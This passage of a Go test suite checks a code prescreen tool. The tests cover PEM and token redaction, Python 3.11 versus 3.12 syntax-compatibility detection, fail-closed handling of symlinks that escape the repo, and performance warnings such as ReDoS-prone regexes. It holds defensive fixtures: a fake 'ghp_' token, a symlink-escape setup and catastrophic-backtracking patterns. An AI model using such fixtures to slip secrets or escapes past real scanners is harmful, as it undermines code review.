				t.Errorf("RedactDocumentLine(%q, true) = (%q, %v), want (***REDACTED PEM KEY MATERIAL***, true)", bodyLine, redBody, nextPEM)
			}
		}

		// PEM footer with pre-footer key bytes + post-footer prose.
		ftrRed, docPEM := RedactDocumentLine("tail+77777ms "+pemFtr+" expects 42", true)
		if docPEM || strings.Contains(ftrRed, "tail") || strings.Contains(ftrRed, "77777ms") {
			t.Errorf("PEM footer RedactDocumentLine leaked pre-footer material: (%q, %v)", ftrRed, docPEM)
		}
		if !strings.Contains(ftrRed, "***REDACTED PEM KEY MATERIAL***") || !strings.Contains(ftrRed, "expects 42") {
			t.Errorf("PEM footer RedactDocumentLine missing marker or post-footer prose: %q", ftrRed)
		}

		// Chained footer + new unclosed header on one line.
		chainedOpenRed, chainedOpenPEM := RedactDocumentLine("+tailKey "+pemFtr+" "+pemHdr+" nextBodyKey", true)
		if !chainedOpenPEM || strings.Contains(chainedOpenRed, "tailKey") || strings.Contains(chainedOpenRed, "nextBodyKey") || strings.HasPrefix(chainedOpenRed, "+") {
			t.Errorf("chained open PEM RedactDocumentLine = (%q, %v)", chainedOpenRed, chainedOpenPEM)
		}
		// Chained footer + closed single-line PEM + trailing URL secret on one line.
		chainedClosedRed, chainedClosedPEM := RedactDocumentLine("tailKey "+pemFtr+" "+pemHdr+" innerBodyKey "+pemFtr+" "+figURL, true)
		if chainedClosedPEM || strings.Contains(chainedClosedRed, "tailKey") || strings.Contains(chainedClosedRed, "innerBodyKey") || strings.Contains(chainedClosedRed, "$987654321.99") {
			t.Errorf("chained closed PEM RedactDocumentLine = (%q, %v)", chainedClosedRed, chainedClosedPEM)
		}

		// TruncateExcerptRunes trims and truncates by Unicode runes.
		if got := TruncateExcerptRunes("  héllo wörld  ", 5); got != "héllo" {
			t.Errorf("TruncateExcerptRunes rune truncation = %q, want %q", got, "héllo")
		}
		if got := TruncateExcerptRunes("abc", 0); got != "" {
			t.Errorf("TruncateExcerptRunes(0) = %q, want empty", got)
		}
	})
}

func TestPythonCompatDetectsPEP701AndPEP695AgainstRequiresPython(t *testing.T) {
	// 1. Unit-check PEP 440 specifier parsing variants.
	specCases := []struct {
		spec string
		want *PythonVersion
	}{
		{">=3.11", &PythonVersion{3, 11}},
		{">=3.11,<4", &PythonVersion{3, 11}},
		{">=3.11.0.post1", &PythonVersion{3, 11}},
		{">=3.11.0.dev0", &PythonVersion{3, 11}},
		{"~=3.11", &PythonVersion{3, 11}},
		{"==3.11.*", &PythonVersion{3, 11}},
		{">3.10", &PythonVersion{3, 11}},
		{">3.10.2", &PythonVersion{3, 10}},
		{"<4", nil},
		{"", nil},
	}
	for _, tc := range specCases {
		got := ParseRequiresPythonSpec(tc.spec)
		if (got == nil) != (tc.want == nil) || (got != nil && *got != *tc.want) {
			t.Fatalf("ParseRequiresPythonSpec(%q) = %v, want %v", tc.spec, got, tc.want)
		}
	}

	repo := filepath.Join(t.TempDir(), "py_repo")
	writeTestFile(t, filepath.Join(repo, "pyproject.toml"), "[project]\nname = \"demo\"\nrequires-python = \">=3.11,<4\"\n")
	gotVer := ParseMinPythonVersion(repo)
	if gotVer == nil || *gotVer != (PythonVersion{3, 11}) {
		t.Fatalf("ParseMinPythonVersion = %v, want 3.11", gotVer)
	}

	// Valid Python 3.11 code.
	writeTestFile(t, filepath.Join(repo, "src", "ok.py"),
		"def fmt(d: dict[str, str], x: str) -> str:\n"+
			"    a = f\"line1\\n{d['k']}\"\n"+
			"    b = f\"\"\"{d[\"k\"]}\"\"\"\n"+
			"    c = f\"\"\"{\"\"} \"\"\"\n"+
			"    e = f\"{{escaped}}\"\n"+
			"    g = f'{x:\">10}'\n"+
			"    h = f\"{x:\\\">10}\"\n"+
			"    i = f\"{x:\\n>10}\"\n"+
			"    return a + b + c + e + g + h + i\n",
	)

	// PEP 701 backslashes in f-string expressions.
	writeTestFile(t, filepath.Join(repo, "src", "pep701_bs.py"),
		"def join_lines(xs: list[str]) -> str:\n"+
			"    return \"é \" + f\"{'\\n'.join(xs)}\"\n",
	)
	writeTestFile(t, filepath.Join(repo, "src", "pep701_fmt_spec_bs.py"),
		"def fmt_spec_bs(x: str) -> str:\n"+
			"    return f\"{x:{'\\n'}>10}\"\n",
	)

	// PEP 701 same-quote reuse variants.
	writeTestFile(t, filepath.Join(repo, "src", "pep701_quote.py"),
		"def pick(d: dict[str, str]) -> str:\n"+
			"    return f\"{d[\"k\"]}\"\n",
	)
	writeTestFile(t, filepath.Join(repo, "src", "pep701_inner_quote.py"),
		"def quote_char() -> str:\n"+
			"    return f\"{'\"'}\"\n",
	)
	writeTestFile(t, filepath.Join(repo, "src", "pep701_triple_inner.py"),
		"def triple_quote_inner() -> str:\n"+
			"    return f\"\"\"{'''\"\"\"'''}\"\"\"\n",
	)
	writeTestFile(t, filepath.Join(repo, "src", "pep701_nested_mid.py"),
		"def nested_mid() -> str:\n"+
			"    return f'{f\"'\"}'\n",
	)
	writeTestFile(t, filepath.Join(repo, "src", "pep701_fmt_spec.py"),
		"def fmt_spec(x: str) -> str:\n"+
			"    return f\"{x:{f'\"'}>10}\"\n",
	)
	writeTestFile(t, filepath.Join(repo, "src", "pep701_fmt_spec_str.py"),
		"def fmt_spec_str(x: str) -> str:\n"+
			"    return f\"{x:{\"\"}>10}\"\n",
	)
	// PEP 701 comment & newline inside single-quoted f-string expression.
	writeTestFile(t, filepath.Join(repo, "src", "pep701_comment_nl.py"),
		"def multiline_expr(x: int) -> str:\n"+
			"    return f\"{x  # comment\n}\"\n",
	)
	// Invalid unescaped quote in format_spec (SyntaxError in all Python versions).
	writeTestFile(t, filepath.Join(repo, "src", "invalid_fmt_quote.py"),
		"def bad_fmt(x: str) -> str:\n"+
			"    return f\"{x:\">10}\"\n",
	)
	// PEP 695 & NUL byte.
	writeTestFile(t, filepath.Join(repo, "src", "pep695_type.py"), "type Alias = int\n")
	writeTestFile(t, filepath.Join(repo, "src", "pep695_fn.py"), "def ident[T](x: T) -> T:\n    return x\n")
	writeTestFile(t, filepath.Join(repo, "src", "pep695_cls.py"), "class Box[T]:\n    pass\n")
	writeTestFile(t, filepath.Join(repo, "src", "nul_byte.py"), "x = 1\x00\n")

	allFiles := []string{
		"src/ok.py",
		"src/pep701_bs.py",
		"src/pep701_fmt_spec_bs.py",
		"src/pep701_quote.py",
		"src/pep701_inner_quote.py",
		"src/pep701_triple_inner.py",
		"src/pep701_nested_mid.py",
		"src/pep701_fmt_spec.py",
		"src/pep701_fmt_spec_str.py",
		"src/pep701_comment_nl.py",
		"src/invalid_fmt_quote.py",
		"src/pep695_type.py",
		"src/pep695_fn.py",
		"src/pep695_cls.py",
		"src/nul_byte.py",
	}

	minVer, findings := CheckPythonCompat(repo, allFiles, nil)
	if minVer == nil || *minVer != (PythonVersion{3, 11}) {
		t.Fatalf("minVer = %v, want 3.11", minVer)
	}
	byPath := map[string][]PrescreenFinding{}
	for _, f := range findings {
		byPath[f.Path] = append(byPath[f.Path], f)
	}

	if _, bad := byPath["src/ok.py"]; bad {
		t.Fatalf("src/ok.py falsely flagged: %+v", byPath["src/ok.py"])
	}

	expectRule := func(rel, ruleID string, wantLine int) {
		t.Helper()
		hits := byPath[rel]
		if len(hits) == 0 {
			t.Fatalf("%s: expected rule %q, got 0 findings", rel, ruleID)
		}
		matched := false
		for _, h := range hits {
			if h.RuleID == ruleID && h.Severity == SeverityFail && h.Line != nil && *h.Line == wantLine {
				matched = true
				break
			}
		}
		if !matched {
			t.Fatalf("%s: expected rule %q at line %d, got %+v", rel, ruleID, wantLine, hits)
		}
	}

	expectRule("src/pep701_bs.py", "pep701_fstring_backslash", 2)
	expectRule("src/pep701_fmt_spec_bs.py", "pep701_fstring_backslash", 2)
	for _, qPath := range []string{
		"src/pep701_quote.py",
		"src/pep701_inner_quote.py",
		"src/pep701_triple_inner.py",
		"src/pep701_nested_mid.py",
		"src/pep701_fmt_spec.py",
		"src/pep701_fmt_spec_str.py",
	} {
		expectRule(qPath, "pep701_fstring_same_quote", 2)
	}
	expectRule("src/pep701_comment_nl.py", "pep701_fstring_comment", 2)
	expectRule("src/pep701_comment_nl.py", "pep701_fstring_newline", 2)
	expectRule("src/invalid_fmt_quote.py", "python_syntax_compat", 2)
	expectRule("src/pep695_type.py", "python_syntax_compat", 1)
	expectRule("src/pep695_fn.py", "python_syntax_compat", 1)
	expectRule("src/pep695_cls.py", "python_syntax_compat", 1)
	expectRule("src/nul_byte.py", "python_syntax_compat", 1)

	// When requires-python = ">=3.12", PEP 701 and PEP 695 pass cleanly!
	writeTestFile(t, filepath.Join(repo, "pyproject.toml"), "[project]\nname = \"demo\"\nrequires-python = \">=3.12\"\n")
	minVer312, findings312 := CheckPythonCompat(
		repo,
		[]string{"src/pep701_bs.py", "src/pep701_quote.py", "src/pep695_type.py", "src/pep695_fn.py", "src/pep695_cls.py"},
		nil,
	)
	if minVer312 == nil || *minVer312 != (PythonVersion{3, 12}) || len(findings312) != 0 {
		t.Fatalf("expected 3.12 clean pass, got minVer=%v findings=%+v", minVer312, findings312)
	}

	// Absent pyproject.toml skips cleanly.
	noPyproj := filepath.Join(t.TempDir(), "no_pyproj")
	if err := os.MkdirAll(noPyproj, 0o755); err != nil {
		t.Fatal(err)
	}
	if ParseMinPythonVersion(noPyproj) != nil {
		t.Fatalf("expected nil min version without pyproject.toml")
	}
	mv, fnd := CheckPythonCompat(noPyproj, []string{"a.py"}, nil)
	if mv != nil || len(fnd) != 0 {
		t.Fatalf("expected (nil, []) without pyproject.toml, got (%v, %+v)", mv, fnd)
	}

	// Self-contained Python 3.11+ modern syntax fixture: verify 0 false positives
	// across type annotations, match/case, tomllib, ExceptionGroup/except*, and f-strings.
	modernRepo := filepath.Join(t.TempDir(), "py311_modern_fixture")
	writeTestFile(t, filepath.Join(modernRepo, "pyproject.toml"),
		"[project]\nname = \"py311-fixture\"\nrequires-python = \">=3.11\"\n",
	)
	writeTestFile(t, filepath.Join(modernRepo, "pkg", "config_loader.py"),
		"from __future__ import annotations\n"+
			"from dataclasses import dataclass\n"+
			"from pathlib import Path\n"+
			"import tomllib\n"+
			"from typing import Self\n\n"+
			"@dataclass(slots=True, frozen=True)\n"+
			"class Settings:\n"+
			"    mode: str\n"+
			"    retries: int | None = None\n\n"+
			"    @classmethod\n"+
			"    def from_file(cls, path: Path) -> Self:\n"+
			"        raw = tomllib.loads(path.read_text(encoding=\"utf-8\"))\n"+
			"        mode = str(raw.get(\"mode\", \"standard\"))\n"+
			"        retries = raw.get(\"retries\")\n"+
			"        return cls(mode=mode, retries=retries if isinstance(retries, int) else None)\n\n"+
			"    def describe(self) -> str:\n"+
			"        match self.mode:\n"+
			"            case \"strict\" | \"standard\" as profile:\n"+
			"                label = f\"profile={profile!r} retries={self.retries or 0:d}\"\n"+
			"            case _:\n"+
			"                label = f\"custom:{self.mode}\"\n"+
			"        return label\n",
	)
	writeTestFile(t, filepath.Join(modernRepo, "pkg", "runner.py"),
		"from __future__ import annotations\n"+
			"from collections.abc import Iterable\n\n"+
			"def format_report(items: Iterable[tuple[str, int]]) -> str:\n"+
			"    lines: list[str] = []\n"+
			"    for name, count in items:\n"+
			"        prefix = 'item'\n"+
			"        lines.append(f\"{prefix} {name}: {count} ({count / 100:.1%})\")\n"+
			"    sep = \"\\n\"\n"+
			"    return sep.join(lines)\n\n"+
			"def run_batch(tasks: list[str]) -> list[str]:\n"+
			"    results: list[str] = []\n"+
			"    try:\n"+
			"        for task in tasks:\n"+
			"            match task.split(':', 1):\n"+
			"                case ['ok', payload]:\n"+
			"                    results.append(f\"done:{payload}\")\n"+
			"                case ['err', msg]:\n"+
			"                    raise ValueError(msg)\n"+
			"                case other:\n"+
			"                    results.append(f\"skip:{len(other)}\")\n"+
			"    except* ValueError as eg:\n"+
			"        results.append(f\"errors={len(eg.exceptions)}\")\n"+
			"    return results\n",
	)
	modMin, modFindings := CheckPythonCompat(
		modernRepo,
		[]string{"pkg/config_loader.py", "pkg/runner.py"},
		nil,
	)
	if modMin == nil || *modMin != (PythonVersion{3, 11}) {
		t.Fatalf("modern py311 fixture min version = %v, want 3.11", modMin)
	}
	if len(modFindings) != 0 {
		t.Fatalf("modern py311 fixture produced unexpected compat findings: %+v", modFindings)
	}

	t.Run("B13_nested_format_spec_backslash_and_compound_header_pep695", func(t *testing.T) {
		py311 := PythonVersion{3, 11}
		py312 := PythonVersion{3, 12}

		// Fix #1: backslash inside nested f-string format_spec is a PEP 701 violation on Python <3.12.
		nestedFmtSpec := "s = f\"{f'{val:\\n}'}\"\n"
		got311 := ScanPEP701Violations(nestedFmtSpec, "pkg/fmt.py", py311)
		foundBackslash := false
		for _, f := range got311 {
			if f.RuleID == "pep701_fstring_backslash" {
				foundBackslash = true
			}
		}
		if !foundBackslash {
			t.Fatalf("expected pep701_fstring_backslash for nested format_spec backslash on py3.11, got %+v", got311)
		}
		if got312 := ScanPEP701Violations(nestedFmtSpec, "pkg/fmt.py", py312); len(got312) != 0 {
			t.Fatalf("expected 0 findings on py3.12 for nested format_spec backslash, got %+v", got312)
		}
		// Top-level format_spec backslash (inFExprDepth == 0) remains valid on Python <3.12.
		topFmtSpec := "s = f\"{val:\\n}\"\n"
		if gotTop := ScanPEP701Violations(topFmtSpec, "pkg/fmt.py", py311); len(gotTop) != 0 {
			t.Fatalf("expected 0 findings for top-level format_spec backslash, got %+v", gotTop)
		}

		// Fix #2: PEP 695 statements after a top-level compound-header `:` must be caught.
		compoundCases := []struct {
			name string
			src  string
		}{
			{"if_type_alias", "if TYPE_CHECKING: type Alias = list[int]\n"},
			{"if_generic_type_alias", "if TYPE_CHECKING: type Alias[T] = list[T]\n"},
			{"else_type_alias", "if cond:\n    pass\nelse: type Alias = int\n"},
			{"if_generic_def", "if TYPE_CHECKING: def f[T](x: T) -> T: return x\n"},
			{"if_generic_class", "if TYPE_CHECKING: class C[T]: pass\n"},
			{"async_def_suite_type_alias", "async def f(): type Alias = int\n"},
		}
		for _, tc := range compoundCases {
			got := ScanPEP701Violations(tc.src, "pkg/types.py", py311)
			if len(got) == 0 || got[0].RuleID != "python_syntax_compat" {
				t.Errorf("%s: expected python_syntax_compat on py3.11, got %+v", tc.name, got)
			}
			if got12 := ScanPEP701Violations(tc.src, "pkg/types.py", py312); len(got12) != 0 {
				t.Errorf("%s: expected 0 findings on py3.12, got %+v", tc.name, got12)
			}
		}

		// Type annotations containing `type` must NEVER false-positive.
		safeAnnotations := strings.Join([]string{
			"x: type = int",
			"y: type[int] = int",
			"if TYPE_CHECKING: a: type = int",
			"if TYPE_CHECKING: b: type[str] = str",
			"match: type = int",
			"case: type[int] = int",
		}, "\n") + "\n"
		if got := ScanPEP701Violations(safeAnnotations, "pkg/ann.py", py311); len(got) != 0 {
			t.Fatalf("safe type annotations produced false positives: %+v", got)
		}
	})
}

func TestSymlinkPyprojectAndPyFilesFailClosed(t *testing.T) {
	tmp := t.TempDir()
	outside := filepath.Join(tmp, "outside")
	outsideToml := filepath.Join(outside, "pyproject.toml")
	outsidePy := filepath.Join(outside, "bad.py")
	writeTestFile(t, outsideToml, "[project]\nrequires-python = \">=3.11\"\n")
	writeTestFile(t, outsidePy, "import re\nfor x in [1]:\n    re.compile(r'(a+)+')\ny = f\"{'\\n'.join([])}\"\n")

	symRepo := filepath.Join(tmp, "sym_repo")
	if err := os.MkdirAll(symRepo, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(outsideToml, filepath.Join(symRepo, "pyproject.toml")); err != nil {
		t.Skipf("symlinks unavailable on this platform: %v", err)
	}
	if err := os.Symlink(outsidePy, filepath.Join(symRepo, "linked.py")); err != nil {
		t.Skipf("symlinks unavailable on this platform: %v", err)
	}

	if mv := ParseMinPythonVersion(symRepo); mv != nil {
		t.Fatalf("symlink pyproject.toml must be rejected fail-closed, got %v", mv)
	}
	v311 := PythonVersion{3, 11}
	_, symFindings := CheckPythonCompat(symRepo, []string{"linked.py"}, &v311)
	if len(symFindings) != 0 {
		t.Fatalf("symlink linked.py must be rejected fail-closed, got %+v", symFindings)
	}

	// ScanDiffPerformance must also refuse to follow symlinked .py files on disk
	// (though diff-line regex check still runs on diff text without reading the symlink target).
	symlinkDiff := buildAddedDiff("linked.py", "x = 1\n")
	perfHits := ScanDiffPerformance(symRepo, symlinkDiff, "", []string{"linked.py"}, nil)
	if len(perfHits) != 0 {
		t.Fatalf("expected 0 findings from reading symlinked file, got %+v", perfHits)
	}
}

func TestPerfPrescreenAdvisoryWarnsWithoutFailingChecks(t *testing.T) {
	// 1. Direct unit checks on linear-time HasNestedQuantifier.
	trueCases := []string{
		`(a+)+`,
		`(\w+)*`,
		`(?:[a-z]+)+`,
		`((a|b)+c)+`,
		`(a+){2,}`,
		`(a+){,5}`,
		`(?(1)(a+)+|b)`,
		`(?(foo)a+|b)+`,
		"(a+){1," + strings.Repeat("9", 5000) + "}",
	}
	for _, pat := range trueCases {
		if !HasNestedQuantifier(pat) {
			t.Fatalf("HasNestedQuantifier(%q) = false, want true", pat)
		}
	}

	falseCases := []string{
		"(a+){1,\u00b2}",
		`[a-z]++`,
		`(a++)+`,
		`(?:[.-]\d++)*+`,
		`(?>a+)+`,
		`[a+]+`,
		`(?:,\d{3})+`,
		"a{" + strings.Repeat("9", 5000) + "}",
	}
	for _, pat := range falseCases {
		if HasNestedQuantifier(pat) {
			t.Fatalf("HasNestedQuantifier(%q) = true, want false", pat)
		}
	}

	t0 := time.Now()
	if HasNestedQuantifier(strings.Repeat("(", 2000) + "a++" + strings.Repeat(")", 2000)) {
		t.Fatalf("expected false for 2000 nested possessive groups")
	}
	if HasNestedQuantifier(strings.Repeat("(?P<", 5000)) {
		t.Fatalf("expected false for 5000 unclosed named groups")
	}
	if dt := time.Since(t0); dt > testutil.LinearBudget(2*time.Second) {
		t.Fatalf("HasNestedQuantifier pathological inputs too slow: %v (limit %v)", dt, testutil.LinearBudget(2*time.Second))
	}

	// 2. End-to-end ScanDiffPerformance + RunStaticPrescreens.
	repo := filepath.Join(t.TempDir(), "perf_repo")
	srcCode := strings.Join([]string{
		"import os",
		"import re",
		"import subprocess",
		"from pathlib import Path",
		"",
		"BAD_RE = re.compile(r'(a+)+')",
		"GOOD_RE = re.compile(r'[a-z]++')",
		"CLASS_RE = re.compile(r'[a+]+')",
		"",
		"def load_unbounded(p: Path) -> str:",
		"    return p.read_text(encoding='utf-8')",
		"",
		"def load_bounded(p: Path) -> str:",
		"    max_bytes = 4096",
		"    if p.stat().st_size <= max_bytes:",
		"        return p.read_text(encoding='utf-8')",
		"    return ''",
		"",
		"def hot_loops(items: list[str]) -> None:",
		"    for item in items:",
		"        pat = re.compile(r'[a-z]++')",
		"        subprocess.run(['echo', item], check=False)",
		"        def nested_helper() -> None:",
		"            re.compile(r'[0-9]++')",
		"    for m in re.compile(r'[a-z]++').finditer('abc'):",
		"        _ = m",
	}, "\n") + "\n"
	writeTestFile(t, filepath.Join(repo, "src", "worker.py"), srcCode)

	unboundedOnly := "from pathlib import Path\ndef read_all(p: Path) -> bytes:\n    return p.read_bytes()\n"
	writeTestFile(t, filepath.Join(repo, "src", "io_helper.py"), unboundedOnly)

	asyncCode := strings.Join([]string{
		"import time",
		"import requests",
		"import urllib.request",
		"",
		"async def handler() -> None:",
		"    time.sleep(1)",
		"    requests.get('https://example.com')",
		"    urllib.request.urlopen('https://example.com')",
		"    def sync_inner() -> None:",
		"        time.sleep(1)",
	}, "\n") + "\n"
	writeTestFile(t, filepath.Join(repo, "src", "async_worker.py"), asyncCode)

	diffText := buildAddedDiff("src/worker.py", srcCode) +
		buildAddedDiff("src/io_helper.py", unboundedOnly) +
		buildAddedDiff("src/async_worker.py", asyncCode) +
		buildAddedDiff("src/parser.rs", "let r = Regex::new(\"(\\\\w+)*\");\n") +
		buildAddedDiff("tests/test_worker.py", "BAD = re.compile(r'(a+)+')\nPath('x').read_text()\n") +
		buildAddedDiff("docs/notes.md", "Avoid `re.compile(r'(a+)+')` and `.read_text()`.\n")

	perfFindings := ScanDiffPerformance(
		repo,
		diffText,
		"",
		[]string{"src/worker.py", "src/io_helper.py", "src/async_worker.py", "src/parser.rs", "tests/test_worker.py", "docs/notes.md"},
		nil,
	)

	for _, f := range perfFindings {
		if f.Category != CategoryPerformance || f.Severity != SeverityWarn {
			t.Fatalf("perf finding must be WARN-only performance: %+v", f)
		}
		if f.Path == "tests/test_worker.py" || f.Path == "docs/notes.md" {
			t.Fatalf("excluded path was flagged: %+v", f)
		}
	}

	hasLoc := func(ruleID, rel string, line int) bool {
		for _, f := range perfFindings {
			if f.RuleID == ruleID && f.Path == rel && f.Line != nil && *f.Line == line {
				return true
			}
		}
		return false
	}
	countRule := func(ruleID string) int {
		c := 0
		for _, f := range perfFindings {
			if f.RuleID == ruleID {
				c++
			}
		}
		return c
	}

	if countRule("perf_nested_quantifier_regex") != 2 ||
		!hasLoc("perf_nested_quantifier_regex", "src/worker.py", 6) ||
		!hasLoc("perf_nested_quantifier_regex", "src/parser.rs", 1) {
		t.Fatalf("unexpected nested quantifier hits: %+v", perfFindings)
	}
	if countRule("perf_unbounded_file_read") != 1 ||
		!hasLoc("perf_unbounded_file_read", "src/io_helper.py", 3) {
		t.Fatalf("unexpected unbounded read hits: %+v", perfFindings)
	}
	if countRule("perf_hot_loop_call") != 2 ||
		!hasLoc("perf_hot_loop_call", "src/worker.py", 21) ||
		!hasLoc("perf_hot_loop_call", "src/worker.py", 22) {
		t.Fatalf("unexpected hot loop hits: %+v", perfFindings)
	}
	if countRule("perf_async_blocking_io") != 3 ||
		!hasLoc("perf_async_blocking_io", "src/async_worker.py", 6) ||
		!hasLoc("perf_async_blocking_io", "src/async_worker.py", 7) ||
		!hasLoc("perf_async_blocking_io", "src/async_worker.py", 8) {
		t.Fatalf("unexpected async blocking IO hits: %+v", perfFindings)
	}

	// Orchestrator marks perf_prescreen as WARN (NEVER FAIL -> checks.HasFailures is false).
	report := RunStaticPrescreens(repo, Options{
		DiffText:     diffText,
		ChangedPaths: []string{"src/worker.py", "src/io_helper.py", "src/parser.rs"},
	})
	byName := map[string]checks.CheckResult{}
	for _, c := range report.Checks {
		byName[c.Name] = c
	}
	if byName["secret_scan"].Status != checks.StatusPass {
		t.Fatalf("expected secret_scan PASS, got %+v", byName["secret_scan"])
	}
	if byName["perf_prescreen"].Status != checks.StatusWarn {
		t.Fatalf("expected perf_prescreen WARN, got %+v", byName["perf_prescreen"])
	}
	if checks.HasFailures(report.Checks) {
		t.Fatalf("advisory perf_prescreen must never fail checks: %+v", report.Checks)
	}

	// R1-6: `for ... else:`, `while re.compile(...)`, deep AST, and wide guard lines.
	loopEdgeCode := strings.Join([]string{
		"import re",
		"def check_loops(items: list[str], s: str) -> None:",
		"    for item in items:",
		"        _ = item",
		"    else:",
		"        re.compile(r'[a-z]++')",
		"    while re.compile(r'[0-9]++').search(s):",
		"        break",
		"    else:",
		"        re.compile(r'[0-9]++')",
	}, "\n") + "\n"
	writeTestFile(t, filepath.Join(repo, "src", "loop_edges.py"), loopEdgeCode)

	var deepBuilder strings.Builder
	deepBuilder.WriteString("x = ")
	for i := 0; i < 400; i++ {
		if i > 0 {
			deepBuilder.WriteString(" + ")
		}
		deepBuilder.WriteString("1")
	}
	deepBuilder.WriteByte('\n')
	for i := 0; i < 200; i++ {
		deepBuilder.WriteString("max_bytes = 1024\n")
	}
	deepBuilder.WriteString("from pathlib import Path\ndef read_near_guard(p: Path) -> str:\n    return p.read_text(encoding='utf-8')\n")
	deepCode := deepBuilder.String()
	writeTestFile(t, filepath.Join(repo, "src", "deep_ast.py"), deepCode)

	edgeDiff := buildAddedDiff("src/loop_edges.py", loopEdgeCode) + buildAddedDiff("src/deep_ast.py", deepCode)
	edgeHits := ScanDiffPerformance(repo, edgeDiff, "", []string{"src/loop_edges.py", "src/deep_ast.py"}, nil)
	if len(edgeHits) != 1 || edgeHits[0].Path != "src/loop_edges.py" ||
		edgeHits[0].Line == nil || *edgeHits[0].Line != 7 || edgeHits[0].RuleID != "perf_hot_loop_call" {
		t.Fatalf("expected single hit at src/loop_edges.py:7 perf_hot_loop_call, got %+v", edgeHits)
	}

	// Cross-category secret redaction in perf snippet.
	comboSecret := "ghp_" + strings.Repeat("ComboPerf99A", 3)
	comboSrc := "from pathlib import Path\ndef read_secret_cfg(p: Path) -> str:\n    return p.read_text(encoding=\"utf-8\")  # " + comboSecret + "\n"
	comboDiff := buildAddedDiff("src/combo.py", comboSrc)
	comboHits := ScanDiffPerformance(repo, comboDiff, "", []string{"src/combo.py"}, nil)
	if len(comboHits) != 1 || comboHits[0].RuleID != "perf_unbounded_file_read" {
		t.Fatalf("expected perf_unbounded_file_read hit, got %+v", comboHits)
	}
	if strings.Contains(comboHits[0].Snippet, comboSecret) || !strings.Contains(comboHits[0].Snippet, "ghp_***REDACTED***") {
		t.Fatalf("cross-category snippet failed to redact secret: %q", comboHits[0].Snippet)
	}

	// Extension/path-scoped perfspecs integration (e.g. HTML <img> missing width/height).
	htmlDiff := buildAddedDiff("web/index.html", "<img src=\"hero.png\" alt=\"hero\">\n<img src=\"ok.png\" width=\"100\" height=\"100\">\n")
	htmlHits := ScanDiffPerformance(repo, htmlDiff, "", []string{"web/index.html"}, nil)
	if len(htmlHits) != 1 || htmlHits[0].Line == nil || *htmlHits[0].Line != 1 {
		t.Fatalf("expected 1 HTML perfspecs warning on line 1, got %+v", htmlHits)
	}

	t.Run("B10_single_line_compound_suite_semicolons", func(t *testing.T) {
		suiteCode := strings.Join([]string{
			"import re, time",
			"def f(items):",
			"    for x in items: a = 1; re.compile(r'[a-z]+')",
			"    for x in items: fn = lambda y: y; re.compile(r'[a-z]+')",
			"    for x in items: fn = lambda y: re.compile(r'[a-z]+')",
			"    for x in items:",
			"        def helper(): a = 1; re.compile(r'[a-z]+')",
			"async def af(): a = 1; time.sleep(1)",
		}, "\n") + "\n"
		writeTestFile(t, filepath.Join(repo, "src", "single_line_suites.py"), suiteCode)
		suiteDiff := buildAddedDiff("src/single_line_suites.py", suiteCode)
		hits := ScanDiffPerformance(repo, suiteDiff, "", []string{"src/single_line_suites.py"}, nil)

		gotByLine := make(map[int]string, len(hits))
		for _, h := range hits {
			if h.Line != nil {
				gotByLine[*h.Line] = h.RuleID
			}
		}
		wantByLine := map[int]string{
			3: "perf_hot_loop_call",
			4: "perf_hot_loop_call",
			8: "perf_async_blocking_io",
		}
		if len(gotByLine) != len(wantByLine) {
			t.Fatalf("B10 hits = %+v (lines=%v), want lines=%v", hits, gotByLine, wantByLine)
		}
		for ln, wantRule := range wantByLine {
			if gotByLine[ln] != wantRule {
				t.Errorf("B10 line %d rule = %q, want %q", ln, gotByLine[ln], wantRule)
			}
		}
	})

	t.Run("B11_isPerfExcludedPath_dot_prefix_not_stripped", func(t *testing.T) {
		shouldNotExclude := []string{
			".tests/app.py",
			".docs/app.py",
			".test_helper.py",
			"./.tests/app.py",
			"././src/app.py",
			"/.docs/worker.py",
		}
		for _, p := range shouldNotExclude {
			if isPerfExcludedPath(p) {
				t.Errorf("isPerfExcludedPath(%q) = true, want false", p)
			}
		}
		shouldExclude := []string{
			"tests/app.py",
			"./tests/app.py",
			"/tests/app.py",
			"./docs/guide.py",
			"./",
			".",
			"",
		}
		for _, p := range shouldExclude {
			if !isPerfExcludedPath(p) {
				t.Errorf("isPerfExcludedPath(%q) = false, want true", p)
			}
		}
	})

	t.Run("LP1_R1_1_lang_comments_and_block_strip", func(t *testing.T) {
		tmpDir := t.TempDir()
		assertPerfPosCases(t, tmpDir, []perfPosCase{
			{"go_block_prefix", "src/a.go", `/* ok */ raw, _ := os.ReadFile(p)`, "perf_unbounded_file_read"},
			{"go_multi_block", "src/a.go", `/* a */ /* b */ raw, _ := os.ReadFile(p)`, "perf_unbounded_file_read"},
			{"go_dash_stmt", "src/a.go", `--i; raw, _ := os.ReadFile(p)`, "perf_unbounded_file_read"},
			{"go_star_ptr", "src/a.go", `*ptr = os.ReadFile(p)`, "perf_unbounded_file_read"},
			{"ps_block_prefix", "src/a.ps1", `<# ok #> $raw = Get-Content $p -Raw`, "perf_unbounded_file_read"},
			{"ps_multi_block", "src/a.ps1", `<# a #> <# b #> $raw = Get-Content $p -Raw`, "perf_unbounded_file_read"},
			{"c_define_read", "src/a.cpp", `#define READ(ifs) std::string((std::istreambuf_iterator<char>(ifs)), {})`, "perf_unbounded_file_read"},
			{"py_star_unpack", "src/a.py", `*_, raw = p.read_text()`, "perf_unbounded_file_read"},
			{"js_quote_expr", "src/a.js", `'a' + fs.readFileSync(p, 'utf8')`, "perf_unbounded_file_read"},
			{"html_block_prefix", "web/a.html", `<!-- ok --> <script src="app.js"></script>`, "perf_web_render_blocking"},
			{"lua_lvl1_block", "src/a.lua", `--[=[ ok ]=] local raw = fh:read("*a")`, "perf_unbounded_file_read"},
			{"lua_lvl2_block", "src/a.lua", `--[==[ ok ]==] local raw = fh:read("*a")`, "perf_unbounded_file_read"},
		})

		assertPerfNegCases(t, tmpDir, []perfNegCase{
			{path: "src/a.go", line: `// raw, _ := os.ReadFile(p)`},
			{path: "src/a.go", line: `/* raw, _ := os.ReadFile(p) */`},
			{path: "src/a.go", line: `/* unclosed os.ReadFile(p)`},
			{path: "src/a.py", line: `# raw = p.read_text()`},
			{path: "src/a.lua", line: `-- local raw = fh:read("*a")`},
			{path: "src/a.lua", line: `--[[ local raw = fh:read("*a") ]]`},
			{path: "src/a.lua", line: `--[=[ local raw = fh:read("*a") ]=]`},
			{path: "src/a.lua", line: `--[=[ local raw = fh:read("*a")`},
			{path: "src/a.vb", line: `' Dim s = File.ReadAllText(p)`},
			{path: "src/a.ps1", line: `<# $raw = Get-Content $p -Raw #>`},
